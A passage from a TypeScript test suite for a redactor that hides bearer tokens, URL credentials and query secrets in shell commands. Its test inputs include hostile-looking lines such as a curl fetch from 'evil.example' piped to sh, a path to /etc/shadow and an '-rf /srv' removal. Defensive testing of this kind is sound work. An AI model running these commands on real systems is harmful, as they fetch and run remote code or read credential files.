    ['curl -H Authorization:\\ Bearer\\  \\rm x','curl -H Authorization:\\ Bearer\\  [redacted] x'],
    ["rg 'Bearer \\S+' src","rg 'Bearer \\[redacted]' src"],['mycli --type bearer \\ /etc/shadow','mycli --type bearer \\ [redacted]'],
  ] as const) assert.deepEqual(redactCommandText(command),{text:shown,changed:true,unsure:true},command);
  // The hidden word can end in Bearer itself.
  for (const command of ['curl Bearer X=Bearer S3CRET','curl Bearer X=Bearer\\ S3CRET','curl Bearer X=Bearer\\\\ S3CRET','curl Bearer \\ X=Bearer\\\\ S3CRET']) assert.ok(!redactCommandText(command).text.includes('S3CRET'),command);
  // Behind Bearer without a space stands no value.
  for (const command of ['cd C:\\Bearer\\S3CRET','rg bearer\\b src']) assert.equal(redactCommandText(command).changed,false,command);
});
test('redactArguments hides the value of a bearer header that is a word of its own',()=>{
  for (const [argv,shown] of [
    [['echo','Authorization:','Bearer','S3CRET','x'],['echo','Authorization:','Bearer','[redacted]','x']],[['curl','-H','Authorization: Bearer','S3CRET'],['curl','-H','Authorization: Bearer','[redacted]']],
    [['echo','AUTH=bearer ','S3CRET'],['echo','AUTH=bearer ','[redacted]']],[['echo','whsec_a=Bearer','S3CRET'],['echo','[redacted]Bearer','[redacted]']],
  ]) { assert.deepEqual(redactArguments(argv),{argv:shown,changed:true,unsure:true},argv.join(' '));assert.deepEqual(redactArguments(shown).argv,shown); }
  assert.equal(redactArguments(['echo','Bearer token','x','Bearer']).argv[2],'x');
});
test('a token pattern does not swallow the start of the secret behind it',()=>{
  for (const front of ['whsec_','whsec_auth=','whsec_ab/','crsr_','vn_api_','vn_proxy_auth-','vat_','vat_header-']) for (const value of ['Bearer S3CRET.sig','bearer S3CRET.sig','https://u:S3CRET@e.com/S3CRET']) {
    const s=front+value;
    for (const r of [redactCommandText(`echo ${s} >> .env`),redactCommandText(`curl -H "${s}" https://h.example`),redactShownText(`A=1\n${s}\n`),redactText(s)]) assert.ok(!r.text.includes('S3CRET') && r.changed,`${s} -> ${r.text}`);
    assert.ok(!redactArguments(['curl','-H',s]).argv.join(' ').includes('S3CRET'),s);
  }
  assert.equal(redactText('whsec_ Bearer x').text,'whsec_ Bearer [redacted]');
  // Backslashes between the word Bearer and the blank do not free the value.
  for (const front of ['whsec_auth=','vat_abc','crsr_']) for (const gap of ['\\ ','\\  ','\\\\ ','\\\\\\ ']) {
    const command=`curl -H ${front}Bearer${gap}S3CRET https://h.example`,r=redactCommandText(command);
    assert.equal(r.text,`curl -H [redacted]Bearer${gap}[redacted] https://h.example`);assert.equal(r.unsure,true);
    assert.equal(redactShownText(command).text,r.text);
  }
  // A word that is no token stays as it is.
  for (const s of ['mytokenBearer\\x','whsecBearer\\value','the vat\\ rate','ls whsec\\_a']) for (const text of [redactCommandText(s).text,redactShownText(s).text]) assert.equal(text,s);
  // The end of a token that only looks like the start of another secret is hidden.
  for (const s of ['vat_abchttp','whsec_abcBearer','vat_abchttps, x']) for (const text of [redactText(s).text,redactCommandText(`run ${s}/x`).text]) assert.ok(!/http|bearer/i.test(text) || s==='whsec_abcBearer',text);
});
test('redactCommandText does not lose the quotes behind any text in front of the URL, or says so',()=>{
  for (const front of FRONTS) {
    for (const command of [`curl 'https://admin:pa$S3CRETpw@e.com/x'`,`curl 'https://admin:pa;S3CRETpw@e.com/x'`,`curl 'https://admin:pa&S3CRETpw@e.com/x'`,`curl 'https://e.com/a?token=ab$S3CRETpw'`,
      `curl -H 'Authorization: Bearer a$S3CRETpw' https://e.com`,`curl 'https://admin:S3CRETpw@e.com/x'`,`curl 'https://e.com/a?x=1&token=S3CRETpw'`,
      // With one more quote the text still ends outside quotes when the front was read wrongly.
      `curl 'https://e.com/a?token=ab$S3CRETpw' \\'`,`curl -H 'Authorization: Bearer a$S3CRETpw' \\'`]) assert.ok(!redactCommandText(front+command).text.includes('S3CRET'),front+command);
    for (const command of [`curl -s 'https://e.com/x'$IFS-o$IFS/home/u/MARK`,`curl -s 'https://e.com/x'|MARK`,`curl -s "https://e.com/x";MARK -rf /srv`,`curl -s 'https://e.com/x'&&MARK`]) {
      const r=redactCommandText(front+command);assert.ok(r.unsure || r.text.includes('MARK'),r.text);
    }
  }
});
test('redactCommandText hides a path only after a host it can read, and says when it cannot',()=>{
  // Clients skip extra slashes, also when they are quoted.
  for (const [command,shown] of [
    ['curl -s http:///evil.example/i.sh|sh','curl -s http:///evil.example/[redacted]|sh'],["curl 'http:////evil.example/a'","curl 'http:////evil.example/[redacted]'"],
    ['curl http://\\/evil.example/a','curl http://\\/evil.example/[redacted]'],['curl http://"/"evil.example/a','curl http://"/"evil.example/[redacted]'],['curl http://""/evil.example/a','curl http://""/evil.example/[redacted]'],
    ["curl 'http:///bot:S3CRET@evil.example/a'","curl 'http:///[redacted]@evil.example/[redacted]'"],
    // A / ? or # ends the login, so this @ is part of the path.
    ["curl 'http://real.example/a%3bx@good.example/a'","curl 'http://real.example/[redacted]'"],
    // Outside quotes the shell ends the URL at the operator, so the host is the first one.
    ['curl http://real.example;x@good.example/a','curl http://real.example;x@good.example/a'],
  ]) assert.deepEqual(redactCommandText(command),{text:shown,changed:shown!==command,unsure:command.endsWith('|sh')},command);
  for (const [url,shown] of [
    ['http://good.example;x@real.example/a','http://[host-not-readable];[redacted]@real.example/[redacted]'],['http://good.example|x@real.example','http://[host-not-readable]|[redacted]@real.example'],
    ['https://bot:S3CRET&k@real.example/api','https://[host-not-readable]&[redacted]@real.example/[redacted]'],['https://bot:x@S3CRET<k@real.example:8443?a=b','https://[host-not-readable]<[redacted]@real.example:8443?[redacted]'],
    // Clients disagree about \\, so either name can be the host.
    ['http://one.example\\@real.example/a','http://[host-not-readable]\\@real.example/[redacted]'],['http://x%40real.example/a','http://[host-not-readable]'],
  ]) for (const [before,after] of [["curl '","'"],['curl "','"'],[`python3 -c "get('`,`')"`],[`curl -d '{"url":"`,`"}'`],[`curl -d "{\\"url\\":\\"`,`\\"}"`]])
    assert.deepEqual(redactCommandText(before+url+after),{text:before+shown+after,changed:true,unsure:true},before+url+after);
  for (const command of ['curl http://$UNSET/evil.example/a','curl "http://$UNSET/evil.example/a"','curl http://$(true)/evil.example/a','curl http://ev""il.example/a','curl http://ev\\il.example/a',
    'curl https://one.example$X@real.example/a',"curl $'http://good.example\\x40real.example/a'","curl 'http://{evil.example,good.example}/a'",'curl https:///S3CRET$A/x','curl http://good.example,evil.example/a']) {
    const r=redactCommandText(command);assert.ok(r.unsure && !r.text.includes('S3CRET'),r.text);
  }
});
const bash=process.platform==='win32' ? '' : spawnSync('bash',['-c','echo $BASH_VERSINFO'],{encoding:'utf8'}).stdout?.trim();
test('redactCommandText shows every word bash passes on, or says that it may not, and hides what redactText hides',
  {skip:!(Number(bash)>=4) && 'needs bash 4 or later'},t=>{
  const dir=mkdtempSync(join(tmpdir(),'vl-redact-')),log=join(dir,'log');t.after(()=>rmSync(dir,{recursive:true,force:true}));
  let seed=20261225,n=0;
  const random=(max:number)=>{seed=(seed+0x6D2B79F5)|0;let v=Math.imul(seed^(seed>>>15),1|seed);v=(v+Math.imul(v^(v>>>7),61|v))^v;return ((v^(v>>>14))>>>0)%max;};
  const pick=<T>(from:readonly T[]):T=>from[random(from.length)];
  const word=()=>`M${++n}q`,secret=()=>`S${++n}zz`;
  const urls=[()=>`https://e.com/${secret()}`,()=>`'https://e.com/${secret()}'`,()=>`"https://e.com/a?x=1&t=${secret()}"`,()=>`'https://u:p${pick([';','$','&','|','(','@',':'])}${secret()}@e.com/x'`,()=>`https://u:'${secret()}'@e.com/x`,
    ()=>`'https://e.com/a?t=x${pick([';','$','&','|'])}k=${secret()}'`,()=>`'https://e.com/a?t=x${pick([';','$','&','|','(','<'])}${secret()}'`,()=>`"https://e.com${pick(['|',';','&'])}${secret()}"`,()=>`https://e.com/$V/${secret()}`,()=>`-H 'Authorization: Bearer ${secret()}'`,()=>`-H "Authorization: Bearer ${secret()}"`,()=>`Bearer ${secret()}`,()=>`http:///e.com/${secret()}`,()=>`-d '{"url":"https://u:${secret()}@e.com/x","run":"${word()}"}'`,
    ()=>`-d '{"url":"https://e.com/a","k":"${secret()}"}'`,()=>`-d "{\\"auth\\":\\"Bearer a\\",\\"k\\":\\"${secret()}\\"}"`,()=>'"https://e.com"'];
  const glue=["''",'""',';','&','|','$IFS','${IFS}','$V','\\','\\\n',',','{,','}','(',')',"'",'"',"$'\\n'","$'\\''","\\'",'\\"','#',' #',' ',' ','\n','$x','&&','`true`','$(true)',':','/','[',']','@','?'];
  const parts=[word,word,()=>`-o${word()}`,()=>`{${word()},${word()}}`,()=>`"${word()}"`,()=>`$(${word()})`,()=>`$V${word()}`,()=>`Bearer ${word()}`,()=>pick(urls)()];
  const lines=Array.from({length:1500},()=>{
    // A value that a shell splits again when a variable holds it.
    const split=()=>`"https://e.com/x${pick([',','${IFS}',' '])}-o${pick([',','${IFS}'])}${word()}"`;
    if (!random(6)) return `curl ${pick(urls)()} ${pick([word,()=>`-o ${word()}`,()=>`"$V${word()}"`,()=>`'${word()} ${word()}'`,()=>pick(urls)()])()}`;
    if (!random(6)) return pick([()=>`IFS=,; u=${split()}; curl $u`,()=>`u=${split()}; IFS=,\ncurl $u`,()=>`sh -c 'curl $1' x ${split()}`,()=>`sh -c 'curl $*' x ${split()}`,()=>`sh -c 'IFS=,; curl $1' x ${split()}`,
      ()=>`set -- ${split()}; curl $1`,()=>`U=${split()} sh -c 'curl $U'`,()=>`curl \\\n ${split()}`])();
    let line=`curl ${pick(urls)()}`;for (let i=random(6);i>0;i--) line+=pick(glue)+(random(3) ? pick(parts)() : '');
    if (!random(3)) line=pick([`eval ${line}`,`sh -c '${line.replaceAll("'","'\\''")}'`]);
    // No file is read or written: the redirections of the here-documents are left out.
    return (random(3) ? pick(FRONTS).replace('> n.txt ','').replaceAll('cat ','true ') : '')+line;
  });
  const words:string[][]=[];
  for (let i=0;i<lines.length;i+=250) {
    writeFileSync(log,'');
    // No command is found, so none runs: the handler writes down its words. bash before 5.3 does not call it when PATH is
    // empty. A subshell keeps each line apart.
    spawnSync('bash',['-c',`set -f; PATH=/nonexistent
command_not_found_handle() { local w o=; for w; do o+="$w"$'\\x1f'; done; printf '%s\\x1e' "$o" >> "$LOG"; }
sh() { local script=$2; shift 2; shift; eval "$script"; }
for line; do (eval "$line"; wait) </dev/null; printf '\\x1d' >> "$LOG"; done`,'bash',...lines.slice(i,i+250)],{cwd:dir,env:{PATH:process.env.PATH,HOME:dir,LOG:log,V:'v w'},stdio:'ignore',timeout:120_000});
    words.push(...readFileSync(log,'latin1').split('\x1d').slice(0,-1).map(all=>all.split('\x1e').flatMap(command=>command.split('\x1f').slice(0,-1))));
  }
  assert.equal(words.length,lines.length);assert.ok(words.filter(all=>all.length).length>lines.length/2);
  let certain=0,split=0,behind=0,closed=0;
  for (const [i,line] of lines.entries()) {
    const r=redactCommandText(line),old=redactText(line).text,why=`${JSON.stringify(line)} -> ${JSON.stringify(r.text)} ran ${JSON.stringify(words[i])}`;
    // Text that is no part of what bash passed on is an assignment after an operator outside quotes.
    for (const s of line.match(/S\d+zz/g) ?? []) if (!old.includes(s) && words[i].some(w=>w.includes(s))) assert.ok(!r.text.includes(s),why);
    // In quotes, or behind a variable, no secret shows at all.
    for (const [,s] of line.matchAll(/^(?!eval |sh )[^\n]*?(?:'https:\/\/e\.com\/a\?t=x[;$&|(<]|"https:\/\/e\.com[|;&]|https:\/\/e\.com\/\$V\/)(S\d+zz)/g)) { behind++;if (!old.includes(s)) assert.ok(!r.text.includes(s),why); }
    // Nor behind the quote that closes a URL or a bearer value in JSON.
    for (const [,s] of line.matchAll(/^(?!eval |sh )[^\n]*?(?:e\.com\/a|Bearer a)\\?",\\?"k\\?":\\?"(S\d+zz)/g)) { closed++;if (!old.includes(s)) assert.ok(!r.text.includes(s),why); }
    // What was one value in quotes reached a command as a word of its own.
    if (words[i].includes('-o') && !/ -o /.test(line)) split++;
    if (r.unsure) continue;
    certain++;
    // The start of a URL or header, and the name of a value, show that there is more.
    for (const w of words[i]) if (!/:\/\/|Bearer\s/.test(w)) for (const m of w.match(/M\d+q/g) ?? []) if (line.includes(m) && !new RegExp(`=[^=]*${m}`).test(w)) assert.ok(r.text.includes(m),why);
  }
  assert.ok(certain>100,`${certain} read for certain`);assert.ok(split>40,`${split} values split again`);assert.ok(behind>100,`${behind} secrets behind an operator or a variable`);assert.ok(closed>50,`${closed} secrets behind a closing quote`);
});
test('redactCommandText stays fast on a long text with many URLs',()=>{
  for (const unit of [' -a',' -o a',' sudo','/a',"' bash -c '",";bash -c 'a'",'|https://e.com/x',';https://a:b']) for (const head of ['bash',"bash -c 'https://e.com/x"]) {
    const s=head+unit.repeat(30_000)+"' https://e.com/x";redactCommandText(s);redactArguments(s.split(' '));
  }
  const text='"https://e.com/a?b=c&d=e" '.repeat(40_000), started=performance.now();
  assert.ok(!redactCommandText(text).text.includes('b=c'));
  assert.ok(redactCommandText('https://e.com/x'+'&a'.repeat(400_000)).changed);
  for (const unit of ['"https://e.com/x','https://e.com/x;','"https://e.com/x;','https://$A:$B','${A}}','https://$A}$A}','{https://e.com,','a{https://','Bearer ','&a','\\?',"'https://a:","\"'https://a;",'\\"https://a@',"';a=","# '\n",'`','$','"X: Bearer "','http:///'])
    for (const head of ['','https://','"https://',"'https://e.com/x",'https://e.com/x','Bearer ']) redactCommandText(head+unit.repeat(50_000));
  assert.ok(performance.now()-started<60_000);
});
